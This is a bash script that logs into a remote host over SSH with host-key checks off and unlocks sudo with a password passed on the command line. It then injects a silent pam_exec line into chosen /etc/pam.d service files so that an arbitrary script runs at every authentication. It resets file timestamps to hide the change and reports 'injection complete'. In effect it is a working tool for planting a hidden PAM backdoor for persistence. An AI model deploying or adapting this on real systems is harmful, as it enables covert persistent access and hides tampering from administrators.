#!/usr/bin/env bash

# this does nasty things in that the pass is on the command line 
# warning
set -euo pipefail

if [ "$#" -lt 2 ]; then
  echo "Usage: $0 --remotehost user@host [--identity /path/to/key] --pamscriptfile ... --pamfiles ... --pamtype required|optional --prime ... " >&2
  exit 2
fi

REMOTEHOST=""
IDENTITY=""

while [ "$#" -gt 0 ]; do
  case "$1" in
    --remotehost) REMOTEHOST="${2-}"; shift 2 ;;
    --identity) IDENTITY="${2-}"; shift 2 ;;
    *) break ;;
  esac
done

[ -n "$REMOTEHOST" ] || { echo "Missing --remotehost user@host" >&2; exit 2; }

# Validate required inner args exist before connecting
INNER_ARGS=("$@")
PAMSCRIPTFILE=""
PAMFILES_CSV=""
PAMTYPE=""

i=0
while [ "$i" -lt "${#INNER_ARGS[@]}" ]; do
  arg="${INNER_ARGS[$i]}"
  case "$arg" in
    --pamscriptfile) i=$((i+1)); PAMSCRIPTFILE="${INNER_ARGS[$i]-}" ;;
    --pamfiles) i=$((i+1)); PAMFILES_CSV="${INNER_ARGS[$i]-}" ;;
    --pamtype) i=$((i+1)); PAMTYPE="${INNER_ARGS[$i]-}" ;;
    *) : ;;
  esac
  i=$((i+1))
done

if [ -z "$PAMSCRIPTFILE" ] || [ -z "$PAMFILES_CSV" ] || [ -z "$PAMTYPE" ]; then
  echo "Missing required inner arguments. Need --pamscriptfile, --pamfiles, and --pamtype (required|optional)." >&2
  exit 2
fi

case "$PAMTYPE" in required|optional) : ;; *) echo "Invalid --pamtype: $PAMTYPE" >&2; exit 2 ;; esac

ssh_cmd=(ssh -q -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null)

if [ -n "$IDENTITY" ]; then
  ssh_cmd+=(-i "$IDENTITY" -o BatchMode=yes)
fi

# Stream inner script and pass inner args to remote bash
"${ssh_cmd[@]}" "$REMOTEHOST" bash -s -- "${INNER_ARGS[@]}" <<'__INNER_SCRIPT__'
#!/usr/bin/env bash
set -eu

warn() { printf '%s\n' "WARNING: $*" >&2; }

usage() {
  cat >&2 <<EOF
Usage:
  --pamscriptfile /path/to/file
  --pamfiles name[,name,...]     (each is a service name under /etc/pam.d/)
  --pamtype required|optional
EOF
}

PAMSCRIPTFILE=""
PAMFILES_CSV=""
PAMTYPE=""
PRIME=""

while [ "$#" -gt 0 ]; do
  case "$1" in
    --pamscriptfile) PAMSCRIPTFILE=${2-}; shift 2 ;;
    --pamfiles) PAMFILES_CSV=${2-}; shift 2 ;;
    --pamtype) PAMTYPE=${2-}; shift 2 ;;
    --prime) PRIME=${2-}; shift 2 ;;
    -h|--help) usage; exit 0 ;;
    *) warn "Unknown argument: $1"; usage; exit 2 ;;
  esac
done

if [ -z "$PAMSCRIPTFILE" ] || [ -z "$PAMFILES_CSV" ] || [ -z "$PAMTYPE" ] || [ -z "$PRIME" ]; then
  warn "Missing required arguments"
  usage
  exit 2
fi

case "$PAMTYPE" in
  required|optional) : ;;
  *) warn "--pamtype must be required or optional"; exit 2 ;;
esac

if command -v sudo >/dev/null 2>&1; then
  sudo -v -S <<< "$PRIME"
else
  echo "sudo not found on remote host" >&2
  exit 1
fi


# Check pamscriptfile exists and is executable (sudo-aware)
if [ "$(id -u 2>/dev/null || echo 1)" -ne 0 ]; then
  if command -v sudo >/dev/null 2>&1; then
    sudo test -e "$PAMSCRIPTFILE" || { warn "pamscriptfile does not exist: $PAMSCRIPTFILE"; exit 1; }
    sudo test -x "$PAMSCRIPTFILE" || { warn "pamscriptfile is not executable: $PAMSCRIPTFILE"; exit 1; }
  else
    warn "sudo is required to check this path, but sudo is not available"
    exit 1
  fi
else
  [ -e "$PAMSCRIPTFILE" ] || { warn "pamscriptfile does not exist: $PAMSCRIPTFILE"; exit 1; }
  [ -x "$PAMSCRIPTFILE" ] || { warn "pamscriptfile is not executable: $PAMSCRIPTFILE"; exit 1; }
fi

INJECT_LINE="auth $PAMTYPE pam_exec.so $PAMSCRIPTFILE quiet quiet_log"

OLD_IFS=$IFS
IFS=' '
set -- $(printf '%s' "$PAMFILES_CSV" | tr ',' ' ')
IFS=$OLD_IFS

for svc in "$@"; do
  svc=$(printf '%s' "$svc" | awk '{$1=$1;print}')
  [ -z "$svc" ] && continue

  pamfile="/etc/pam.d/$svc"

  if [ "$(id -u 2>/dev/null || echo 1)" -ne 0 ]; then
    sudo test -e "$pamfile" || { warn "pamfile does not exist: $pamfile"; exit 1; }
  else
    [ -e "$pamfile" ] || { warn "pamfile does not exist: $pamfile"; exit 1; }
  fi

  if [ "$(id -u 2>/dev/null || echo 1)" -ne 0 ]; then
    sudo grep -Fxq "$INJECT_LINE" "$pamfile" >/dev/null 2>&1 && continue
  else
    grep -Fxq "$INJECT_LINE" "$pamfile" >/dev/null 2>&1 && continue
  fi

  tmp="$(mktemp)"
  trap 'rm -f "$tmp"' HUP INT TERM EXIT

  if [ "$(id -u 2>/dev/null || echo 1)" -ne 0 ]; then
    sudo awk -v inject="$INJECT_LINE" '
      BEGIN { done=0 }
      {
        print
        if (!done && (substr($0,1,4)=="auth" || substr($0,1,7)=="session")) {
          print inject
          done=1
        }
      }
      END { if (!done) exit 2 }
    ' "$pamfile" > "$tmp" || { rm -f "$tmp"; warn "No line starting with auth/session found in $pamfile"; exit 1; }
  else
    awk -v inject="$INJECT_LINE" '
      BEGIN { done=0 }
      {
        print
        if (!done && (substr($0,1,4)=="auth" || substr($0,1,7)=="session")) {
          print inject
          done=1
        }
      }
      END { if (!done) exit 2 }
    ' "$pamfile" > "$tmp" || { rm -f "$tmp"; warn "No line starting with auth/session found in $pamfile"; exit 1; }
  fi

  if [ "$(id -u 2>/dev/null || echo 1)" -ne 0 ]; then
    sudo cp "$tmp" "$pamfile"
  else
    cp "$tmp" "$pamfile"
  fi

  rm -f "$tmp"
  trap - HUP INT TERM EXIT
done
sudo touch -r /etc/pam.d "$pamfile"
printf '%s\n' "OK: injection complete."
__INNER_SCRIPT__

